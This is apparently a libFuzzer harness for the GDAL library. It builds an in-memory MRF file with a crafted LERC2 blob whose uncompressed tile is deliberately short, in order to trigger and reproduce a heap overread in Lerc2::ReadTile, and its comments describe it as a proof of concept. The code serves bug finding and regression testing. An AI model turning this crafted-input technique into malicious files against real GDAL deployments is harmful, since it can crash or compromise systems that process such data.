#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <algorithm>

#include "gdal.h"
#include "cpl_conv.h"
#include "cpl_vsi.h"
#include "gdal_alg.h"
#include "gdal_frmts.h"

// ---------------------------------------------------------------------------
// H1: drive Lerc2::ReadTile<non-Byte> with a comprFlag==0 (uncompressed) tile.
//
// Route (new, not used by earlier harnesses which went via the raw fuzzer
// GDALOpen of an arbitrary blob): we *construct* an MRF container in /vsimem
// (a .mrf XML header + a .lrc data file holding a hand-built LERC2 blob) whose
// band data type is Int32/Float32, so LERC_Band::Decompress instantiates
// Decode<GInt32>/Decode<float> and therefore ReadTile<GInt32>/ReadTile<float>.
// The comprFlag==0 branch then copies numPixel*sizeof(T) bytes from the blob
// with no end-of-blob check -> heap overread for a short blob & wide type.
//
// The fuzzer owns nRows/nCols, dt, maxZError, geometry and the tile payload;
// we only emit the fixed magic/version so the library enters the LERC2 branch.
// ---------------------------------------------------------------------------

static void PutInt(std::string& s, int v) {
    unsigned char b[4];
    memcpy(b, &v, 4);                 // little-endian host (OSS-Fuzz x86-64)
    s.append(reinterpret_cast<char*>(b), 4);
}
static void PutDouble(std::string& s, double v) {
    unsigned char b[8];
    memcpy(b, &v, 8);
    s.append(reinterpret_cast<char*>(b), 8);
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size) {
    static bool inited = false;
    if (!inited) {
        GDALAllRegister();
        CPLSetConfigOption("GDAL_SKIP", "CAD");
        inited = true;
    }

    if (size < 16)
        return 0;

    // --- carve controlling fields from the fuzz bytes ---------------------
    // byte 0 : data type selector (0=>Int32, 1=>Float32)
    // bytes 1-2 : nCols (1..64), bytes 3-4 : nRows (1..64)
    // byte 5 : microBlockSize (1..32)
    // byte 6 : readDataOneSweep flag (forced 0 so we hit ReadTiles)
    // remaining bytes : spliced into the tile payload region
    const uint8_t* p = data;
    int dtSel     = p[0] & 1;
    int nCols     = 1 + (p[1] % 64);
    int nRows     = 1 + ((p[2] | (p[3] << 8)) % 64);
    int mbSize    = 1 + (p[5] % 32);

    const bool useFloat = (dtSel == 1);
    const char* mrfDT   = useFloat ? "Float32" : "Int32";
    // LERC2 internal DataType codes: enum { DT_Char, DT_Byte, DT_Short,
    // DT_UShort, DT_Int, DT_UInt, DT_Float, DT_Double } -> Int=4, Float=6.
    const int  lercDT   = useFloat ? 6 : 4;

    // numValidPixel must be > 0 (so Decode does not early-return) and
    // zMin != zMax (so it does not take the const-image fast path).
    const int numValidPixel = nCols * nRows;

    // ----- Build the LERC2 blob -----------------------------------------
    // Header layout mirrors Lerc2::ReadHeader / GetHeaderInfo:
    //   magic "Lerc2 " (6 bytes) + version(int) + 7 ints + 3 doubles.
    // Field order used by the vulnerable checkout:
    //   nRows, nCols, numValidPixel, microBlockSize, blobSize, dt,
    //   maxZError, zMin, zMax.
    std::string blob;
    blob.append("Lerc2 ", 6);        // magic/key (includes trailing space)
    PutInt(blob, 2);                  // version (>1, but maxZError!=0.5 so no Huffman)

    PutInt(blob, nRows);
    PutInt(blob, nCols);
    PutInt(blob, numValidPixel);
    PutInt(blob, mbSize);

    size_t blobSizePos = blob.size();
    PutInt(blob, 0);                  // blobSize placeholder, patched below

    PutInt(blob, lercDT);

    // maxZError != 0.5 to avoid the Huffman path entirely.
    PutDouble(blob, 1.0);            // maxZError
    PutDouble(blob, 0.0);            // zMin
    PutDouble(blob, 100.0);          // zMax  (zMin != zMax)

    // ReadMask: with numValidPixel == total pixels the mask is "all valid"
    // and typically encoded as a 0-length run; emit the compact form the
    // reader expects (numBytesMask == 0 means all valid).
    PutInt(blob, 0);                 // numBytesMask = 0 -> all valid

    // readDataOneSweep flag = 0 -> take ReadTiles path.
    blob.push_back('\0');

    // ----- Per-tile data (comprFlag==0, uncompressed) -------------------
    // ReadTiles walks tiles of mbSize x mbSize. The very first tile has
    // j0 == 0, so testCode must equal (j0>>3)&15 == 0, i.e. bits 2345 == 0,
    // bits 0-1 == 0 (comprFlag==0), bits 6-7 (data type used) arbitrary.
    // We emit a single comprFlag byte of 0x00 then LET THE REMAINING FUZZ
    // BYTES be the (deliberately too-short) payload: the reader will copy
    // numPixel * sizeof(T) bytes regardless of how many we actually provide.
    blob.push_back('\0');            // comprFlag for first tile: 0 => uncompressed

    // Splice the leftover fuzz bytes as tile payload (short on purpose so the
    // wide-type copy overruns the heap allocation in IReadBlock).
    size_t off = 6;
    if (off < size)
        blob.append(reinterpret_cast<const char*>(p + off), size - off);

    // Patch blobSize so Decompress's "blobSize <= src.size" check passes:
    // set it to the actual blob length.
    int blobSizeVal = static_cast<int>(blob.size());
    memcpy(&blob[blobSizePos], &blobSizeVal, 4);

    // ----- Build the MRF .mrf XML header --------------------------------
    // pagesize must match the LERC header geometry (nCols x nRows) and the
    // band datatype must map to the LERC dt, else Decompress bails before
    // reaching ReadTile. We put the whole raster in a single page/tile.
    std::string mrf;
    mrf += "<MRF_META>\n";
    mrf += "  <Raster>\n";
    char buf[512];
    snprintf(buf, sizeof(buf),
             "    <Size x=\"%d\" y=\"%d\" c=\"1\"/>\n", nCols, nRows);
    mrf += buf;
    snprintf(buf, sizeof(buf),
             "    <PageSize x=\"%d\" y=\"%d\" c=\"1\"/>\n", nCols, nRows);
    mrf += buf;
    snprintf(buf, sizeof(buf),
             "    <Compression>LERC</Compression>\n");
    mrf += buf;
    snprintf(buf, sizeof(buf),
             "    <DataType>%s</DataType>\n", mrfDT);
    mrf += buf;
    mrf += "  </Raster>\n";
    mrf += "  <GeoTags>\n";
    mrf += "    <BoundingBox minx=\"0\" miny=\"0\" maxx=\"1\" maxy=\"1\"/>\n";
    mrf += "  </GeoTags>\n";
    mrf += "  <Rsets model=\"uniform\"/>\n";
    mrf += "  <DataValues/>\n";
    mrf += "</MRF_META>\n";

    // ----- Build the data file and an index file ------------------------
    // The MRF index is a sequence of 16-byte records (offset:8, size:8),
    // big-endian. One page => one record pointing at our blob at offset 0.
    std::string idx;
    {
        // offset = 0 (8 bytes BE)
        for (int i = 0; i < 8; i++) idx.push_back('\0');
        // size = blob.size() (8 bytes BE)
        uint64_t sz = static_cast<uint64_t>(blob.size());
        unsigned char be[8];
        for (int i = 0; i < 8; i++)
            be[i] = static_cast<unsigned char>((sz >> (8 * (7 - i))) & 0xff);
        idx.append(reinterpret_cast<char*>(be), 8);
    }

    // ----- Materialise into /vsimem (heap-owned copies, no stack aliasing) -
    // VSIFileFromMemBuffer with bTakeOwnership=TRUE: the pointers we hand it
    // are heap allocations that the VFS now owns; we never free or reference
    // them again, so there is no use-after-scope.
    const char* mrfName = "/vsimem/h1_test.mrf";
    const char* datName = "/vsimem/h1_test.lrc";   // default data file name
    const char* idxName = "/vsimem/h1_test.idx";   // default index file name

    {
        GByte* mrfCopy = static_cast<GByte*>(CPLMalloc(mrf.size()));
        memcpy(mrfCopy, mrf.data(), mrf.size());
        VSILFILE* f = VSIFileFromMemBuffer(mrfName, mrfCopy, mrf.size(), TRUE);
        if (f) VSIFCloseL(f);
    }
    {
        GByte* datCopy = static_cast<GByte*>(CPLMalloc(blob.size()));
        memcpy(datCopy, blob.data(), blob.size());
        VSILFILE* f = VSIFileFromMemBuffer(datName, datCopy, blob.size(), TRUE);
        if (f) VSIFCloseL(f);
    }
    {
        GByte* idxCopy = static_cast<GByte*>(CPLMalloc(idx.size()));
        memcpy(idxCopy, idx.data(), idx.size());
        VSILFILE* f = VSIFileFromMemBuffer(idxName, idxCopy, idx.size(), TRUE);
        if (f) VSIFCloseL(f);
    }

    CPLPushErrorHandler(CPLQuietErrorHandler);

    GDALDatasetH hDS = GDALOpen(mrfName, GA_ReadOnly);
    if (hDS) {
        int nBands = GDALGetRasterCount(hDS);
        if (nBands >= 1) {
            GDALRasterBandH hBand = GDALGetRasterBand(hDS, 1);
            if (hBand) {
                int xs = GDALGetRasterXSize(hDS);
                int ys = GDALGetRasterYSize(hDS);
                // New route into the region: ComputeRasterMinMax reaches
                // GetLockedBlockRef -> IReadBlock -> LERC_Band::Decompress ->
                // Decode<T> -> ReadTiles -> ReadTile<T>, distinct from the
                // Checksum path used by the seed harness. Drive both so that
                // on a fixed build the whole exploration runs.
                double adfMinMax[2] = {0.0, 0.0};
                GDALComputeRasterMinMax(hBand, FALSE, adfMinMax);

                // Also exercise the checksum path (the anchor) so the PoC
                // still reproduces at the same trigger gate.
                GDALChecksumImage(hBand, 0, 0,
                                  std::min(1024, xs),
                                  std::min(1024, ys));
            }
        }
        GDALClose(hDS);
    }

    CPLPopErrorHandler();

    VSIUnlink(mrfName);
    VSIUnlink(datName);
    VSIUnlink(idxName);

    return 0;
}